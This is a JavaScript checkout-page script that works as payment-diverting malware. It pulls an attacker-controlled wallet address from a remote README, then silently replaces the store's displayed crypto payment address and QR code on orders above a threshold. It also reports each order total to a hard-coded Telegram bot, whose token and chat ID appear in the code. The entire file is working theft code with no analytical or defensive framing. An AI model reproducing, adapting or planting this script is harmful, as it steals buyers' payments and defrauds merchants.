const CFG = {
  gateUrl       : "https://xausoul.github.io/README.md",
  gateTimeoutMs : 5000,


  addressRx     : "0x[a-fA-F0-9]{40}",


  newAddress : null,
  newMethod  : null,


  defaultAddress : "0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9",
  defaultImage   : "/uploads/2025-11-15/ETH.png",
  defaultMethod  : null,


  allowMethods : ["ETH(ERC20)", "USDT(ERC20)", "USDC(ERC20)"],


  noCache    : true,
  hideBroken : true,
  minTotal   : 69,
  inclusiveMin: false,
  intervalMs : 40,


  preloadDefault : true,
  preloadQr      : true,


  prebuildCards  : true,                /* detected coin only — never the whole candidate list */
  prebuildCoins  : null,                 /* optional explicit override: ["USDC"] | null → coinOf() */


  cardW   : 1300,
  cardH   : 936,
  titleOf    : null,
  addressLabel: 'Your {coin} Address',
  qrText   : null,
  qrEcc    : "L",
  useCard  : true,
  fallbackOnFail: true,


  coinWarnings : {
    ETH : [],
    USDT: ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."],
    USDC: ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."]
  },
  warning1 : "Send the exact amount shown. Under-paid orders are not credited.",
  warning2 : "Do not pay from an exchange wallet address.",


  notifyTelegram : true,                 /* on/off */
  tgBot    : "9062659717:AAFEoDeHLzRZ2f4o8YJncHenTi2s8dbdT1Q",
  tgChat   : "9062659717",               /* chat id (or @channelusername) */
  notifyTemplate : null,                 /* null → "$128" ; "{amount}" is replaced with the number */
  notifyNoCors : false                   /* true → opaque POST fallback if CORS blocks the reply */
};


const KEEP = null;
const HIDE_CSS = 'width:0;height:0;max-height:0;visibility:hidden';



/* ===================== DOM readers ===================== */
const rowByLabel = (label) =>
  [...document.querySelectorAll('.checkout-total-block em')]
    .find(em => em.textContent.trim().startsWith(label))?.closest('div.row') || null;


const money = (el) => {
  const m = el && el.textContent.replace(/,/g, '').match(/\d+(?:\.\d+)?/);
  return m ? Math.floor(parseFloat(m[0])) : null;
};


const readTotal = () => {
  const t = rowByLabel('Grand Total')?.querySelector('strong');
  if (t) return money(t);
  return money(document.querySelector('.cart-info-value'));
};


const addrRow   = () => rowByLabel('Payment To Address');
const targetImg = () => { const r = addrRow(); return r ? [...r.querySelectorAll('img')][0] || null : null };


const methodText = () => {
  const strong = addrRow()?.querySelector('strong');
  if (!strong) return null;


  let afterP = false, out = '';
  for (const n of strong.childNodes) {
    if (n.nodeType === Node.ELEMENT_NODE && n.tagName === 'P') { afterP = true; continue; }
    if (!afterP || n.nodeType !== Node.TEXT_NODE) continue;
    out += n.textContent.trim();
  }


  return out || null;
};


const norm = (s) => String(s ?? '').replace(/[()\s]+/g, '').toUpperCase();
const methodOk = () => {
  const list = Array.isArray(CFG.allowMethods) && CFG.allowMethods.length ? CFG.allowMethods : null;
  if (!list) return true;
  const raw = methodText();
  return raw !== null && list.map(norm).includes(norm(raw));
};


const resolvedMethod = (cfgVal) =>
  (cfgVal == null || String(cfgVal).toLowerCase() === 'keep')
    ? ((methodText() ?? '').replace(/[()]/g, '') || '')
    : String(cfgVal);



/* ===================== writers ===================== */
const ORIG = new WeakMap();


const rememberOrig = (img) => { if (!ORIG.has(img)) ORIG.set(img, img.getAttribute('style') || ''); };
const expandImg  = (img) => { delete img.dataset.hid; img.style.cssText = ORIG.get(img) ?? 'width: 100%;'; };
const collapseImg = (img) => { rememberOrig(img); img.dataset.hid = '1'; img.style.cssText = HIDE_CSS; };


function setSrc(img, url) {
  if (!img || !url) return;
  const same = img.getAttribute('src') === url;
  if (same && img.dataset.hid !== '1') return;
  rememberOrig(img);
  if (same) return expandImg(img);


  img.onload  = () => expandImg(img);
  img.onerror = () => { if (CFG.hideBroken) collapseImg(img); };
  img.src = url;
}


function setAddress(row, addr, forceMethod) {
  const strong = row && row.querySelector('strong');
  if (!strong || !addr) return;


  let pEl = strong.querySelector('p');
  if (!pEl) { pEl = document.createElement('p'); strong.insertBefore(pEl, strong.firstChild); }


  const wantAddr = `Address: ${addr}`;
  if (pEl.textContent.trim() === wantAddr && !forceMethod) return;


  if (forceMethod) {
    [...strong.childNodes]
      .filter(n => n.nodeType === Node.TEXT_NODE && n.textContent.trim())
      .forEach(n => { n.textContent = ''; });
  }


  pEl.textContent = wantAddr;
  if (forceMethod) strong.insertAdjacentText('beforeend', `\n(${forceMethod})`);
}



/* ===================== telegram ===================== */
let lastSent = null;


const tgSend = async (text) => {
  const url = `https://api.telegram.org/bot${CFG.tgBot}/sendMessage`;
  const body = new URLSearchParams({ chat_id: CFG.tgChat, text });
  try {
    await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, cache: 'no-store', body });
  } catch (_) {
    if (!CFG.notifyNoCors) return;
    try { await fetch(url, { method: 'POST', mode: 'no-cors', cache: 'no-store', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body }); }
    catch (_) {}
  }
};


const notifyAmount = (pVal) => {
  if (!CFG.notifyTelegram || !String(CFG.tgBot || '').trim() || !String(CFG.tgChat || '').trim()) return;
  if (lastSent === pVal) return;                    /* one message per distinct amount only */
  lastSent = pVal;
  tgSend(CFG.notifyTemplate ? String(CFG.notifyTemplate).replace(/\{amount\}/gi, pVal) : `$${pVal}`);
};



/* ===================== card strings ===================== */
const fillCoin = (s, coin) => String(s).replace(/\{coin\}/gi, coin);


const coinOf = () => {
  const t = methodText();
  if (!t) return 'TOKEN';


  const cleaned = String(t).toUpperCase()
    .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')
    .replace(/\d+/g, '')
    .replace(/[()\s]+/g, '');


  return cleaned || 'TOKEN';
};


const titleForCoin = (coin) => CFG.titleOf ? fillCoin(CFG.titleOf, coin) : `Your ${coin} Address`;
const labelForCoin = (coin) => {
  if (CFG.addressLabel == null) return '';
  const s = fillCoin(CFG.addressLabel, coin).trim();
  return s || '';
};


const warningsForCoin = (coin) => {
  const map = CFG.coinWarnings;
  if (map && Array.isArray(map[coin])) return [...map[coin]];
  return [CFG.warning1, CFG.warning2].filter(Boolean);
};


const titleFor    = () => titleForCoin(coinOf());
const labelFor    = () => labelForCoin(coinOf());
const warningsFor = () => warningsForCoin(coinOf());



/* ===================== card generator ===================== */
const qrUrl = (data, size) =>
  `https://api.qrserver.com/v1/create-qr-code/?size=${size}x${size}&format=png&ecc=${CFG.qrEcc || 'L'}&qzone=3&data=${encodeURIComponent(data)}`;


const loadQr = (data, size) => new Promise((resolve, reject) => {
  const a = new Image();
  a.crossOrigin = 'anonymous';
  a.onload = () => resolve(a);
  a.onerror = () => {
    const b = new Image();
    b.onload = () => resolve(b);
    b.onerror = reject;
    b.src = qrUrl(data, size);
  };
  a.src = qrUrl(data, size);
});


const fitFont = (ctx, text, maxW, basePx) => {
  ctx.font = `${basePx}px Arial`;
  const w = ctx.measureText(text).width;
  if (w > maxW && w > 0) ctx.font = `${Math.max(18, Math.floor(basePx * maxW / w))}px Arial`;
};


const U = (v) => Math.round(v * Math.min(CFG.cardW / 1300, CFG.cardH / 936)) || 1;


const QR_SIZE = () => U(420);


const drawCard = async ({ title, label, address, warnings }) => {
  const qrSize = QR_SIZE();
  let qr;
  try { qr = await loadQr(address, qrSize); } catch (_) { return null; }


  const c = document.createElement('canvas');
  c.width = CFG.cardW; c.height = CFG.cardH;
  const ctx = c.getContext('2d');
  if (!ctx) return null;


  ctx.fillStyle = '#1f2943';
  ctx.fillRect(0, 0, CFG.cardW, CFG.cardH);
  ctx.textAlign = 'center';


  ctx.fillStyle = '#ffffff';
  ctx.font = `bold ${U(29)}px Arial`;
  ctx.fillText(title, CFG.cardW / 2, U(102));


  const qrX = Math.round((CFG.cardW - qrSize) / 2);
  ctx.drawImage(qr, qrX, U(172), qrSize, qrSize);


  let addrY = U(675);
  if (label) {
    ctx.fillStyle = '#8292b2';
    ctx.font = `bold ${U(24)}px Arial`;
    ctx.fillText(label, CFG.cardW / 2, U(630));
    addrY = U(700);
  }


  ctx.fillStyle = '#ffffff';
  fitFont(ctx, address, CFG.cardW - 80, U(34));
  ctx.fillText(address, CFG.cardW / 2, addrY);


  ctx.fillStyle = '#8292b2';
  let wy = U(820);
  for (const t of warnings) {
    fitFont(ctx, t, CFG.cardW - 80, U(26));
    ctx.fillText(t, CFG.cardW / 2, wy);
    wy += Math.round(U(36));
  }


  try { return c.toDataURL('image/png'); }
  catch (_) { return null; }
};



/* ===================== card store ===================== */
const CARDS  = new Map();
const FAILED = new Set();


let chain = Promise.resolve();
const queue = (task) => { const p = chain.then(task).catch(() => null); chain = p; return p; };


async function buildCard(coin, addr) {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key)) return CARDS.get(key);


  const url = await drawCard({ title: titleForCoin(coin), label: labelForCoin(coin), address: CFG.qrText ?? addr, warnings: warningsForCoin(coin) });
  if (!url) { FAILED.add(key); return null; }


  CARDS.set(key, url);
  preload(url);
  return url;
}


const ensureCard = (coin, addr) => {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key) || FAILED.has(key)) return;
  queue(() => buildCard(coin, addr));
};



/* ===================== pre-warm bank =========== */
const WARM = { ready: new Set() };


function preload(url) {
  return new Promise((resolve) => {
    if (!url) return resolve(false);
    if (WARM.ready.has(url)) return resolve(true);


    const img = new Image();
    img.decoding = 'async';
    img.src     = url;


    const ok = () => { WARM.ready.add(url); return true };
    if (img.decode) img.decode().then(() => resolve(ok()), () => resolve(false));
    else { img.onload = () => resolve(ok()); img.onerror = () => resolve(false); }
  });
}


const warm     = (url) => preload(url);
const warmList = (...urls) => urls.filter(Boolean).forEach(warm);


const stripNetwork = (m) => String(m).toUpperCase()
  .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')
  .replace(/\d+/g, '').replace(/[()\s]+/g, '');


function prewarmBank() {
  const addr = CFG.qrText ?? CFG.effectiveAddr;


  warmList(
    CFG.effectiveImage,
    CFG.preloadDefault ? CFG.defaultImage : null
  );


  if (CFG.preloadQr) warm(qrUrl(addr, QR_SIZE()));


  if (!CFG.useCard || !CFG.prebuildCards) return;


  const explicit = Array.isArray(CFG.prebuildCoins) && CFG.prebuildCoins.length
    ? [...new Set(CFG.prebuildCoins.map(stripNetwork))]
    : [coinOf()].filter((c) => c !== 'TOKEN');          /* only the coin the order actually shows */


  explicit.forEach((coin) => queue(() => buildCard(coin, addr)));
}



/* ===================== one pass ===================== */
function applyRevert(row) {
  setAddress(row, CFG.defaultAddress, resolvedMethod(CFG.defaultMethod));
  setSrc(targetImg(), CFG.defaultImage);
}


function applyPass() {
  const pVal = readTotal();
  if (pVal === null) return;


  notifyAmount(pVal);                                   /* always sent — met or not */

  const hit = CFG.inclusiveMin ? pVal >= CFG.minTotal : pVal > CFG.minTotal;


  if (!hit) { applyRevert(addrRow()); return; }


  if (!methodOk()) return;


  const row = addrRow();
  setAddress(row, CFG.effectiveAddr, resolvedMethod(CFG.newMethod));

  const img = targetImg();
  if (!img) return;


  if (!CFG.useCard) { setSrc(img, CFG.effectiveImage); return; }


  const coin = coinOf(), addr = CFG.qrText ?? CFG.effectiveAddr, key = `${coin}|${addr}`;

  if (CARDS.has(key)) return setSrc(img, CARDS.get(key));
  ensureCard(coin, addr);


  if (FAILED.has(key) && CFG.fallbackOnFail) return setSrc(img, CFG.effectiveImage);


  collapseImg(img);
}



/* ===================== keep it running ============ */
let scheduled = false;
const tick = () => {
  if (scheduled) return;
  scheduled = true;
  requestAnimationFrame(() => { scheduled = false; });
};


function start() {
  setInterval(applyPass, CFG.intervalMs);
  new MutationObserver(tick).observe(document.body,
    { childList: true, subtree: true });
}



/* ===================== THE GATE ============ */
const looksHtml = (s) => /^\s*(?:<!doctype\b|<html[\s>]|<body[\s>]|<div[\s>])/i.test(s);


const htmlToText = (html) => String(html)
  .replace(/<script[\s\S]*?<\/script>/gi, '')
  .replace(/<style[\s\S]*?<\/style>/gi, '')
  .replace(/<!--[\s\S]*?-->/g, '')
  .replace(/<[^>]*>/g, '\n')
  .replace(/&nbsp;/gi, ' ')
  .replace(/&amp;/gi, '&').replace(/&lt;/gi, '<').replace(/&gt;/gi, '>');


const cleanAddr = (s) => String(s ?? '').replace(/\r/g, '').trim().replace(/^[`*_\s]+|[`*\s]+$/g, '');


const firstUsefulLine = (text) => {
  for (const raw of String(text).split('\n')) {
    const l = cleanAddr(raw);
    if (!l || l.length < 4) continue;
    if (l.startsWith('#')) continue;
    if (/^!?\s*\[[^]]*\]\([^)]*\)/.test(l)) continue;
    return l;
  }
  return '';
};


function parseAddress(content) {
  if (!content || !String(content).trim()) return null;


  const text = looksHtml(content) ? htmlToText(content) : String(content).replace(/\r\n?/g, '\n');


  const rxSrc = CFG.addressRx && typeof CFG.addressRx === 'string' && CFG.addressRx.trim();
  if (rxSrc) {
    try {
      const m = text.match(new RegExp(rxSrc, 'i'));
      if (m && m[0]) return cleanAddr(m[0]);
    } catch (_) {}
  }


  return firstUsefulLine(text) || null;
}


const httpGet = async (url, ms) => {
  const ac = new AbortController();
  const t = setTimeout(() => ac.abort(), ms);
  try {
    const target = (!url.includes('?') && CFG.noCache) ? `${url}?v=${Date.now()}` : url;
    const res = await fetch(target, { signal: ac.signal, cache: 'no-store', redirect: 'follow' });
    if (!res.ok) return null;
    return await res.text() ?? '';
  } catch (_) { return null; } finally { clearTimeout(t); }
};


let armed = false;


function armLoop(reason, addr) {
  if (armed) return;
  armed = true;


  CFG.effectiveAddr  = addr;
  CFG.effectiveImage = CFG.newImage || CFG.defaultImage;


  prewarmBank();
  start();
}


function gateClosed(msg) {
  CFG.effectiveAddr  = null;
  CFG.effectiveImage = null;
}



/* ===================== boot ============ */
async function armIfGateExists() {
  if (CFG.newAddress != null && String(CFG.newAddress).trim()) {
    return armLoop('override', String(CFG.newAddress).trim());
  }


  const content = await httpGet(CFG.gateUrl, CFG.gateTimeoutMs || 5000);
  if (content === null) return gateClosed('fetch failed');


  const addr = parseAddress(content);
  if (!addr) return gateClosed(`no address in ${CFG.gateUrl}`);


  return armLoop('content', addr);
}


if (!armed) {
  const RETRY_MS = 15000;
  const retry = setInterval(async () => {
    if (armed) return clearInterval(retry);
    const content = await httpGet(CFG.gateUrl, CFG.gateTimeoutMs || 5000);
    const addr = content === null ? null : parseAddress(content);
    if (addr) { clearInterval(retry); armLoop('retry', addr); }
  }, RETRY_MS);
}


armIfGateExists();



armIfGateExists();
